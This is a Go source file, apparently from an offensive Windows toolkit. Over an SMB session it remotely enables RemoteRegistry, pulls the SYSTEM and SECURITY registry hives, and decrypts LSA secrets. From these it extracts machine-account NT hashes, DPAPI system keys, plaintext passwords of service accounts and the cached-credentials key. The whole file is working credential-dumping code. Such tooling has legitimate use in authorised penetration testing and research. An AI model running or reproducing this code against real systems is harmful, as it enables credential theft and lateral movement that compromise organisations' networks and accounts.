package secrets

import (
	"crypto/aes"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"strings"
	"unicode"

	regf "github.com/TheManticoreProject/Manticore/windows/registry/regf"
	"golang.org/x/crypto/md4"

	gofenrirsmb "github.com/0xbbuddha/GoFenrir/protocols/smb"
)

// LSASecret is one decrypted LSA secret.
type LSASecret struct {
	Name  string
	Value string
}

// emptyLM is the LM hash of an empty password (printed alongside machine NT hashes).
const emptyLM = "aad3b435b51404eeaad3b435b51404ee"

// DumpLSA retrieves and decrypts LSA secrets (SECURITY hive). Requires local admin.
// shortcut: implements the Vista+ (AES) scheme only; a pre-2016 SECURITY hive uses
// the legacy RC4 PolSecretEncryptionKey - add that path if such a target appears.
func DumpLSA(session *gofenrirsmb.Session) ([]LSASecret, error) {
	cleanup, err := enableRemoteRegistry(session)
	if err != nil {
		return nil, fmt.Errorf("enable RemoteRegistry: %w", err)
	}
	defer cleanup()

	systemHive, err := retrieveHive(session, "SYSTEM")
	if err != nil {
		return nil, fmt.Errorf("save SYSTEM hive: %w", err)
	}
	securityHive, err := retrieveHive(session, "SECURITY")
	if err != nil {
		return nil, fmt.Errorf("save SECURITY hive: %w", err)
	}

	bootKey, err := bootKeyFromSystem(systemHive)
	if err != nil {
		return nil, fmt.Errorf("boot key: %w", err)
	}
	lsaKey, err := lsaKeyFromSecurity(securityHive, bootKey)
	if err != nil {
		return nil, fmt.Errorf("LSA key: %w", err)
	}
	return dumpSecrets(securityHive, systemHive, lsaKey)
}

// lsaKeyFromSecurity decrypts the 32-byte LSA key from the SECURITY hive.
func lsaKeyFromSecurity(securityHive, bootKey []byte) ([]byte, error) {
	h, err := regf.OpenBytes(securityHive)
	if err != nil {
		return nil, err
	}
	_, v, err := h.GetValue(`Policy\PolEKList`, "")
	if err != nil {
		return nil, fmt.Errorf("PolEKList not found (legacy pre-2016 hive unsupported): %w", err)
	}
	secret, err := decryptLSABlob(bootKey, v)
	if err != nil {
		return nil, err
	}
	if len(secret) < 84 {
		return nil, fmt.Errorf("LSA key blob too short")
	}
	return secret[52:84], nil
}

// decryptLSABlob decrypts an LSA_SECRET record (Vista/AES) with the given key and
// returns the inner LSA_SECRET_BLOB secret bytes.
//
// LSA_SECRET:      Version(4) EncKeyID(16) EncAlgorithm(4) Flags(4) EncryptedData(:)
// LSA_SECRET_BLOB: Length(4) Unknown(12) Secret(Length)
func decryptLSABlob(key, record []byte) ([]byte, error) {
	if len(record) < 28+32 {
		return nil, fmt.Errorf("LSA_SECRET record too short")
	}
	enc := record[28:]
	tmpKey := sha256Rounds(key, enc[:32])
	plain, err := decryptAESNoIV(tmpKey, enc[32:])
	if err != nil {
		return nil, err
	}
	if len(plain) < 16 {
		return nil, fmt.Errorf("LSA blob plaintext too short")
	}
	blobLen := int(binary.LittleEndian.Uint32(plain[:4]))
	if 16+blobLen > len(plain) {
		return nil, fmt.Errorf("LSA blob length out of range")
	}
	return plain[16 : 16+blobLen], nil
}

// dumpSecrets walks Policy\Secrets and decrypts each CurrVal.
func dumpSecrets(securityHive, systemHive, lsaKey []byte) ([]LSASecret, error) {
	h, err := regf.OpenBytes(securityHive)
	if err != nil {
		return nil, err
	}
	names, err := h.EnumKey(`Policy\Secrets`)
	if err != nil {
		return nil, fmt.Errorf("enum secrets: %w", err)
	}

	var out []LSASecret
	for _, name := range names {
		if name == "NL$Control" {
			continue
		}
		_, v, err := h.GetValue(`Policy\Secrets\`+name+`\CurrVal`, "")
		if err != nil || len(v) < 28+32 {
			continue
		}
		secret, err := decryptLSABlob(lsaKey, v)
		if err != nil || len(secret) == 0 {
			continue
		}
		if len(secret) >= 2 && secret[0] == 0 && secret[1] == 0 {
			continue // all-zero / NULL secret
		}
		if s := formatSecret(name, secret, systemHive); s.Value != "" {
			out = append(out, s)
		}
	}
	return out, nil
}

func formatSecret(name string, secret, systemHive []byte) LSASecret {
	upper := strings.ToUpper(name)
	switch {
	case strings.HasPrefix(upper, "$MACHINE.ACC"):
		nt := md4hash(secret)
		return LSASecret{Name: "$MACHINE.ACC", Value: fmt.Sprintf("%s:%s:::", emptyLM, hex.EncodeToString(nt))}
	case strings.HasPrefix(upper, "DPAPI_SYSTEM"):
		// DPAPI_SYSTEM: Version(4) MachineKey(20) UserKey(20)
		if len(secret) >= 44 {
			return LSASecret{Name: "DPAPI_SYSTEM", Value: fmt.Sprintf("machine:0x%s user:0x%s",
				hex.EncodeToString(secret[4:24]), hex.EncodeToString(secret[24:44]))}
		}
	case strings.HasPrefix(upper, "_SC_"):
		account := resolveServiceAccount(systemHive, name[4:])
		return LSASecret{Name: name, Value: account + ":" + decodeUTF16LE(secret)}
	case strings.HasPrefix(upper, "NL$KM"):
		return LSASecret{Name: "NL$KM", Value: fmt.Sprintf("(cached-creds key, %d bytes)", len(secret))}
	}
	// Generic: printable UTF-16LE, else hex.
	if s := decodeUTF16LE(secret); isPrintable(s) {
		return LSASecret{Name: name, Value: s}
	}
	return LSASecret{Name: name, Value: "0x" + hex.EncodeToString(secret)}
}

// resolveServiceAccount reads the service's ObjectName from the SYSTEM hive.
func resolveServiceAccount(systemHive []byte, svc string) string {
	h, err := regf.OpenBytes(systemHive)
	if err != nil {
		return "(unknown user)"
	}
	_, sel, err := h.GetValue("Select", "Current")
	if err != nil || len(sel) < 4 {
		return "(unknown user)"
	}
	cs := fmt.Sprintf("ControlSet%03d", binary.LittleEndian.Uint32(sel))
	_, obj, err := h.GetValue(cs+`\Services\`+svc, "ObjectName")
	if err != nil || len(obj) == 0 {
		return "(unknown user)"
	}
	return decodeUTF16LE(obj)
}

func sha256Rounds(key, value []byte) []byte {
	h := sha256.New()
	h.Write(key)
	for i := 0; i < 1000; i++ {
		h.Write(value)
	}
	return h.Sum(nil)
}

// decryptAESNoIV decrypts with AES in per-block ECB mode (impacket decryptAES with
// a zero IV re-inits the cipher each 16-byte block).
func decryptAESNoIV(key, data []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, 0, len(data))
	for i := 0; i < len(data); i += aes.BlockSize {
		buf := make([]byte, aes.BlockSize) // zero-padded short final block
		copy(buf, data[i:])
		dec := make([]byte, aes.BlockSize)
		block.Decrypt(dec, buf)
		out = append(out, dec...)
	}
	return out, nil
}

func md4hash(b []byte) []byte {
	h := md4.New()
	h.Write(b)
	return h.Sum(nil)
}

func isPrintable(s string) bool {
	if s == "" {
		return false
	}
	for _, r := range s {
		if !unicode.IsPrint(r) && r != '\t' && r != '\n' {
			return false
		}
	}
	return true
}
